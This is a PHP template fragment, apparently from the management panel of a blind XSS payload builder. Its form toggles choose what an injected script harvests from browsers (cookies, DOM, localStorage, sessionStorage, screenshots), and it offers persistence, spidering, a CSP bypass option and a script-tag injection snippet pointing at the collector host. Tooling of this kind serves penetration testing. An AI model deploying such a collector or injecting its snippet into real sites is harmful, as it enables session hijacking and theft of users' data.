        <button class="btn" type="button" id="tester-run"><?= e(t('builder.test_run')) ?></button>
        <button class="btn ghost" type="button" data-tester-close><?= e(t('builder.test_close')) ?></button>
      </div>
    </div>
  </div>
</div>

<div id="access-modal" class="modal centered" hidden>
  <div class="modal-backdrop" data-modal-close></div>
  <div class="modal-box" role="dialog" aria-modal="true" aria-label="<?= e(t('payloads.access_title')) ?>">
    <div class="modal-head">
      <h2><?= e(t('payloads.access_title')) ?></h2>
      <button class="btn ghost small" type="button" data-modal-close>×</button>
    </div>
    <div class="modal-body">
      <form method="post">
        <input type="hidden" name="csrf" value="<?= e(csrf_token()) ?>">
        <input type="hidden" name="action" value="access_add">
        <input type="hidden" name="id" value="<?= e((string) $detailPayload['id']) ?>">
        <div class="field">
          <span class="field-label"><?= e(t('payloads.access_add_user')) ?></span>
          <div class="access-add-row">
            <input name="username" required placeholder="<?= e(t('payloads.access_username_placeholder')) ?>" spellcheck="false">
            <span class="level-seg" role="radiogroup" aria-label="<?= e(t('payloads.access_add_user')) ?>">
              <label><input type="radio" name="level" value="view" checked><span><?= e(t('payloads.access_view')) ?></span></label>
              <label><input type="radio" name="level" value="edit"><span><?= e(t('payloads.access_edit')) ?></span></label>
            </span>
            <button class="btn small" type="submit"><?= e(t('payloads.access_add_btn')) ?></button>
          </div>
          <p class="muted small" style="margin:8px 0 0"><?= e(t('payloads.access_desc')) ?></p>
        </div>
      </form>
      <?php $accessList = is_array($detailPayload['access'] ?? null) ? $detailPayload['access'] : []; ?>
      <?php if ($accessList === []): ?>
        <p class="muted small"><?= e(t('payloads.access_only_you')) ?></p>
      <?php else: ?>
        <ul class="access-list">
          <?php foreach ($accessList as $entry): if (!is_array($entry)) continue; ?>
          <li>
            <span class="strong"><?= e((string) ($entry['username'] ?? '')) ?></span>
            <span class="mode-chip"><?= e((string) ($entry['level'] ?? 'view')) ?></span>
            <form method="post" class="inline">
              <input type="hidden" name="csrf" value="<?= e(csrf_token()) ?>">
              <input type="hidden" name="action" value="access_remove">
              <input type="hidden" name="id" value="<?= e((string) $detailPayload['id']) ?>">
              <input type="hidden" name="username" value="<?= e((string) ($entry['username'] ?? '')) ?>">
              <button class="btn ghost small" type="submit">×</button>
            </form>
          </li>
          <?php endforeach; ?>
        </ul>
      <?php endif; ?>
    </div>
  </div>
</div>

<div id="transfer-modal" class="modal centered" hidden>
  <div class="modal-backdrop" data-modal-close></div>
  <div class="modal-box" role="dialog" aria-modal="true" aria-label="<?= e(t('payloads.transfer_title')) ?>">
    <form method="post">
      <input type="hidden" name="csrf" value="<?= e(csrf_token()) ?>">
      <input type="hidden" name="action" value="transfer">
      <input type="hidden" name="id" value="<?= e((string) $detailPayload['id']) ?>">
      <div class="modal-head">
        <h2><?= e(t('payloads.transfer_title')) ?></h2>
        <button class="btn ghost small" type="button" data-modal-close>×</button>
      </div>
      <div class="modal-body">
        <p class="muted small" style="margin:0 0 12px"><?= e(t('payloads.transfer_desc')) ?></p>
        <div class="field">
          <label class="field-label" for="transfer-owner"><?= e(t('payloads.new_owner')) ?></label>
          <select id="transfer-owner" name="new_owner_id">
            <?php foreach (users_store()->all() as $ou): if ((string) ($ou['id'] ?? '') === (string) ($detailPayload['owner_id'] ?? '')) continue; ?>
              <option value="<?= e((string) ($ou['id'] ?? '')) ?>"><?= e((string) ($ou['username'] ?? '')) ?></option>
            <?php endforeach; ?>
          </select>
        </div>
        <div class="modal-actions">
          <button class="btn ghost" type="button" data-modal-close><?= e(t('builder.autopick_cancel')) ?></button>
          <button class="btn" type="submit"><?= e(t('payloads.transfer_btn')) ?></button>
        </div>
      </div>
    </form>
  </div>
</div>

<div id="delete-modal" class="modal centered" hidden>
  <div class="modal-backdrop" data-modal-close></div>
  <div class="modal-box" role="dialog" aria-modal="true" aria-label="<?= e(t('payloads.delete_title')) ?>">
    <form method="post">
      <input type="hidden" name="csrf" value="<?= e(csrf_token()) ?>">
      <input type="hidden" name="action" value="delete">
      <input type="hidden" name="id" value="<?= e((string) $detailPayload['id']) ?>">
      <div class="modal-head">
        <h2><?= e(t('payloads.delete_title')) ?></h2>
        <button class="btn ghost small" type="button" data-modal-close>×</button>
      </div>
      <div class="modal-body">
        <p class="muted small" style="margin:0"><?= e(sprintf(t('payloads.delete_desc'), (string) ($detailPayload['name'] ?? ''))) ?></p>
        <div class="modal-actions">
          <button class="btn ghost" type="button" data-modal-close><?= e(t('builder.autopick_cancel')) ?></button>
          <button class="btn danger" type="submit"><?= e(t('payloads.delete')) ?></button>
        </div>
      </div>
    </form>
  </div>
</div>

<div class="card" id="payload-create">
  <?php if ($detailPayload === null): ?><h2><?= e(t('payloads.create_title')) ?></h2><?php endif; ?>
  <form method="post" class="form" id="payload-create-form">
    <input type="hidden" name="csrf" value="<?= e(csrf_token()) ?>">
    <input type="hidden" name="action" value="<?= $detailPayload !== null ? 'update' : 'create' ?>">
    <?php if ($detailPayload !== null): ?><input type="hidden" name="id" value="<?= e((string) $detailPayload['id']) ?>"><?php endif; ?>
    <?php if (($detailLevel ?? '') === 'view'): ?><fieldset disabled style="border:0;padding:0;margin:0;min-width:0"><?php endif; ?>
    <input type="hidden" name="kind" id="new_kind" value="script">
    <input type="hidden" name="payload" id="new_payload" value="">
    <label><?= e(t('payloads.name')) ?><input name="name" value="<?= e((string) ($detailPayload['name'] ?? '')) ?>" placeholder="<?= e(t('payloads.placeholder_name')) ?>" required></label>
    <label><?= e(t('payloads.description')) ?><input name="description" value="<?= e((string) ($detailPayload['description'] ?? '')) ?>" placeholder="<?= e(t('payloads.placeholder_desc')) ?>"></label>
    <div class="rac-panels">
      <section class="panel rac-panel">
        <h3><?= e(t('payloads.panel_collect')) ?></h3>
        <div class="rac-toggles">
          <label class="rac-toggle"><span><?= e(t('payloads.collect_url')) ?></span><input type="checkbox" name="collect_url"<?= (!empty($detailCfg['collect']['url']) || $detailPayload === null) ? ' checked' : '' ?>></label>
          <label class="rac-toggle"><span><?= e(t('payloads.collect_ip')) ?></span><input type="checkbox" name="collect_ip"<?= (!empty($detailCfg['collect']['ip']) || $detailPayload === null) ? ' checked' : '' ?>></label>
          <label class="rac-toggle"><span><?= e(t('payloads.collect_referer')) ?></span><input type="checkbox" name="collect_referer"<?= (!empty($detailCfg['collect']['referer']) || $detailPayload === null) ? ' checked' : '' ?>></label>
          <label class="rac-toggle"><span><?= e(t('payloads.collect_ua')) ?></span><input type="checkbox" name="collect_ua"<?= (!empty($detailCfg['collect']['ua']) || $detailPayload === null) ? ' checked' : '' ?>></label>
          <label class="rac-toggle"><span>Cookies</span><input type="checkbox" name="collect_cookies"<?= (!empty($detailCfg['collect']['cookies']) || $detailPayload === null) ? ' checked' : '' ?>></label>
          <label class="rac-toggle"><span>DOM</span><input type="checkbox" name="collect_dom"<?= (!empty($detailCfg['collect']['dom']) || $detailPayload === null) ? ' checked' : '' ?>></label>
          <label class="rac-toggle"><span>localStorage</span><input type="checkbox" name="collect_ls"<?= (!empty($detailCfg['collect']['ls']) || $detailPayload === null) ? ' checked' : '' ?>></label>
          <label class="rac-toggle"><span>sessionStorage</span><input type="checkbox" name="collect_ss"<?= (!empty($detailCfg['collect']['ss']) || $detailPayload === null) ? ' checked' : '' ?>></label>
          <label class="rac-toggle"><span><?= e(t('payloads.collect_csp')) ?></span><input type="checkbox" name="collect_csp"<?= (!empty($detailCfg['collect']['csp']) || $detailPayload === null) ? ' checked' : '' ?>></label>
          <label class="rac-toggle"><span><?= e(t('payloads.collect_screenshot')) ?></span><input type="checkbox" name="collect_screenshot"<?= !empty($detailCfg['collect']['screenshot']) ? ' checked' : '' ?>></label>
        </div>
        <p class="muted small" style="margin:10px 0 0"><?= e(t('payloads.screenshot_note')) ?></p>
      </section>
      <section class="panel rac-panel">
        <h3><?= e(t('payloads.panel_behaviour')) ?></h3>
        <div class="rac-stack">
          <label class="rac-toggle"><span><strong><?= e(t('payloads.persistent_title')) ?></strong><small class="muted small"><?= e(t('payloads.persistent_opt')) ?></small></span><input type="checkbox" name="persistent"<?= !empty($detailCfg['persistent']) ? ' checked' : '' ?>></label>
          <label class="rac-toggle"><span><strong><?= e(t('payloads.spider_title')) ?></strong><small class="muted small"><?= e(t('payloads.spider_opt')) ?></small></span><input type="checkbox" name="spider"<?= !empty($detailCfg['spider']) ? ' checked' : '' ?>></label>
          <label class="rac-toggle"><span><strong><?= e(t('payloads.shortboost_title')) ?></strong><small class="muted small"><?= e(t('payloads.shortboost_opt')) ?></small></span><input type="checkbox" name="shortboost"<?= !empty($detailCfg['shortboost']) ? ' checked' : '' ?>></label>
          <div class="rac-toggle is-static"><span><strong><?= e(t('payloads.csp_bypass_title')) ?></strong><small class="muted small"><?= e(t('payloads.csp_bypass_note')) ?></small></span><span class="mode-chip">collector</span></div>
        </div>
      </section>
      <section class="panel rac-panel">
        <h3><?= e(t('payloads.panel_extract')) ?></h3>
        <textarea name="pages" rows="3" placeholder="/admin&#10;/checkout*"><?= e(implode("\n", (array) ($detailCfg['pages'] ?? []))) ?></textarea>
        <span class="muted small"><?= e(t('payloads.pages_hint')) ?></span>
      </section>
      <section class="panel rac-panel">
        <h3><?= e(t('payloads.panel_filters')) ?></h3>
        <label for="new_identifier"><?= e(t('payloads.identifier_label')) ?><input id="new_identifier" name="identifier" value="<?= e((string) ($detailCfg['identifier'] ?? '')) ?>" placeholder="racoon.example.com/billing" spellcheck="false"><span class="muted small"><?= e(t('payloads.identifier_hint')) ?></span></label>
        <div class="filter-row" style="margin-top:10px">
          <input id="filter_domain" type="text" placeholder="<?= e(t('payloads.filter_placeholder')) ?>" autocomplete="off" spellcheck="false">
          <select id="filter_type">
            <option value="allow"><?= e(t('payloads.filter_allow')) ?></option>
            <option value="deny"><?= e(t('payloads.filter_deny')) ?></option>
          </select>
          <button type="button" class="btn small" id="filter_add"><?= e(t('payloads.filter_add')) ?></button>
        </div>
        <div id="filter_chips" class="chips"></div>
        <p class="muted small" id="filter_empty" style="margin:8px 0 0"><?= e(t('payloads.filters_empty')) ?></p>
        <input type="hidden" name="filters" id="filters_json" value="<?= e(json_encode($detailCfg['filters'] ?? ['allow' => [], 'deny' => []])) ?>">
      </section>
      <section class="panel rac-panel">
        <h3><?= e(t('payloads.custom_js')) ?></h3>
        <textarea name="customjs" rows="5" placeholder="<?= e(t('payloads.custom_js_placeholder')) ?>"><?= e((string) ($detailCfg['customjs'] ?? '')) ?></textarea>
        <span class="muted small"><?= e(t('payloads.custom_js_hint')) ?></span>
      </section>
      <section class="panel rac-panel">
        <h3><?= e(t('payloads.customjs_after')) ?></h3>
        <textarea name="customjs_after" rows="5" placeholder="<?= e(t('payloads.custom_js_placeholder')) ?>"><?= e((string) ($detailCfg['customjs_after'] ?? '')) ?></textarea>
      </section>
    </div>
    <?php if (($detailLevel ?? '') === 'view'): ?></fieldset><?php endif; ?>
    <section class="panel rac-panel" style="grid-column:1/-1">
      <h3><?= e(t('payloads.panel_extensions')) ?></h3>
      <div class="rac-stack">
        <label class="rac-toggle"><span><strong><?= e(t('payloads.ext_enhanced_title')) ?> <span class="muted small">2.0</span></strong><small class="muted small"><?= e(t('payloads.ext_enhanced_desc')) ?></small></span><input type="checkbox" name="extensions[enhanced]"<?= (!empty($detailCfg['extensions']['enhanced']) || $detailPayload === null) ? ' checked' : '' ?>></label>
        <label class="rac-toggle"><span><strong><?= e(t('payloads.ext_platform_title')) ?> <span class="muted small">2.0</span></strong><small class="muted small"><?= e(t('payloads.ext_platform_desc')) ?></small></span><input type="checkbox" name="extensions[platform]"<?= (!empty($detailCfg['extensions']['platform']) || $detailPayload === null) ? ' checked' : '' ?>></label>
        <label class="rac-toggle"><span><strong><?= e(t('payloads.ext_scanner_title')) ?> <span class="muted small">2.0</span></strong><small class="muted small"><?= e(t('payloads.ext_scanner_desc')) ?></small></span><input type="checkbox" name="extensions[scanner]"<?= (!empty($detailCfg['extensions']['scanner']) || $detailPayload === null) ? ' checked' : '' ?>></label>
      </div>
    </section>
    <button class="btn" type="submit"<?= (($detailLevel ?? '') === 'view') ? ' disabled' : '' ?>><?= e($detailPayload !== null ? t('payloads.save_btn') : t('payloads.create_btn')) ?></button>
  </form>
  <p class="muted"><?= e(t('payloads.inject_hint')) ?></p>
  <?php
    $snippetIdentifier = trim((string) ($detailCfg['identifier'] ?? ''), '/');
    $snippetHost = $snippetIdentifier !== '' ? $snippetIdentifier : $appHost;
    if (!empty($detailCfg['shortboost'])) {
        $snippetSlash = strpos($snippetHost, '/');
        $snippetHost = $snippetSlash === false
            ? shortboost_host($snippetHost)
            : shortboost_host(substr($snippetHost, 0, $snippetSlash)) . substr($snippetHost, $snippetSlash);
    }
    $snippetSrc = $snippetIdentifier !== '' ? '//' . $snippetHost : '//' . $snippetHost . '/p.php?slug=' . $builderSlug;
  ?>
  <pre class="code" id="snippet-template">&lt;script src="<?= e($snippetSrc) ?>"&gt;&lt;/script&gt;</pre>
</div>

<?php if ($detailPayload !== null): ?>
<script>
window.__PAYLOAD_FILTERS = <?= json_encode(array_values(array_merge(
    array_map(static fn ($d): array => ['domain' => (string) $d, 'type' => 'allow'], (array) ($detailCfg['filters']['allow'] ?? [])),
    array_map(static fn ($d): array => ['domain' => (string) $d, 'type' => 'deny'], (array) ($detailCfg['filters']['deny'] ?? []))
))) ?>;
</script>
<?php endif; ?>
<script>
(function () {
  var filterI18n = {
    allow: <?= json_encode(t('payloads.filter_allow'), JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT) ?>,
    deny: <?= json_encode(t('payloads.filter_deny'), JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT) ?>,
    removeAria: <?= json_encode(t('payloads.filter_remove_aria'), JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT) ?>
  };
  var items = window.__PAYLOAD_FILTERS || [];
  var chips = document.getElementById('filter_chips');
  var empty = document.getElementById('filter_empty');
  var json = document.getElementById('filters_json');
  if (!chips || !json) return;

  function render() {
    chips.innerHTML = '';
    items.forEach(function (item) {
      var chip = document.createElement('span');
      chip.className = 'chip ' + (item.type === 'deny' ? 'deny' : 'allow');

      var label = document.createElement('span');
      label.textContent = (item.type === 'deny' ? filterI18n.deny : filterI18n.allow) + ' ' + item.domain;
      chip.appendChild(label);

      var x = document.createElement('button');
      x.type = 'button';
      x.className = 'chip-x';
      x.textContent = '\u00d7';
      x.setAttribute('aria-label', filterI18n.removeAria.replace(':domain', item.domain));
      x.addEventListener('click', function () {
        items = items.filter(function (i) { return i !== item; });
        render();
      });
      chip.appendChild(x);
      chips.appendChild(chip);
    });

    if (empty) empty.style.display = items.length ? 'none' : '';
    json.value = JSON.stringify({
      allow: items.filter(function (i) { return i.type === 'allow'; }).map(function (i) { return i.domain; }),
      deny: items.filter(function (i) { return i.type === 'deny'; }).map(function (i) { return i.domain; })
    });
  }

  function add() {
    var input = document.getElementById('filter_domain');
    var type = document.getElementById('filter_type').value;
    var domain = input.value.trim();
    if (!domain) return;
    if (!/^(\*\.)?(?:[a-zA-Z\d](?:[a-zA-Z\d\-]{0,61}[a-zA-Z\d])?\.)*[a-zA-Z\d](?:[a-zA-Z\d\-]{0,61}[a-zA-Z\d])?$/.test(domain)) {
      input.focus();
      return;
    }
    items.push({ domain: domain, type: type === 'deny' ? 'deny' : 'allow' });
    input.value = '';
    render();
  }

  var addBtn = document.getElementById('filter_add');
  if (addBtn) addBtn.addEventListener('click', add);

  var domainInput = document.getElementById('filter_domain');
  if (domainInput) {
    domainInput.addEventListener('keydown', function (e) {
      if (e.key === 'Enter') {
        e.preventDefault();
        add();
      }
    });
  }

  render();
})();
</script>


<?php endif; ?>

<script>
(function () {
  function close(m) { if (m) m.hidden = true; }
  document.querySelectorAll('[data-modal-open]').forEach(function (b) {
    b.addEventListener('click', function () {
      var m = document.getElementById(b.getAttribute('data-modal-open'));
      if (!m) return;
      m.hidden = false;
      var f = m.querySelector('input:not([type="hidden"]), select, textarea');
      if (f) f.focus();
    });
  });
  document.querySelectorAll('[data-modal-close]').forEach(function (b) {
    b.addEventListener('click', function () { close(b.closest('.modal')); });
  });
  document.addEventListener('keydown', function (ev) {
    if (ev.key === 'Escape') document.querySelectorAll('.modal.centered').forEach(function (m) { m.hidden = true; });
  });
  document.querySelectorAll('tr.payload-row[data-href]').forEach(function (row) {
    row.addEventListener('click', function (ev) {
      if (ev.target.closest('a, button, input, select, textarea, label, form')) return;
      window.location.href = row.getAttribute('data-href');
    });
  });
})();
</script>

<?php layout_footer($detailPayload !== null ? ['assets/shortboost.js?v=1', 'assets/payload-builder.js?v=25'] : []); ?>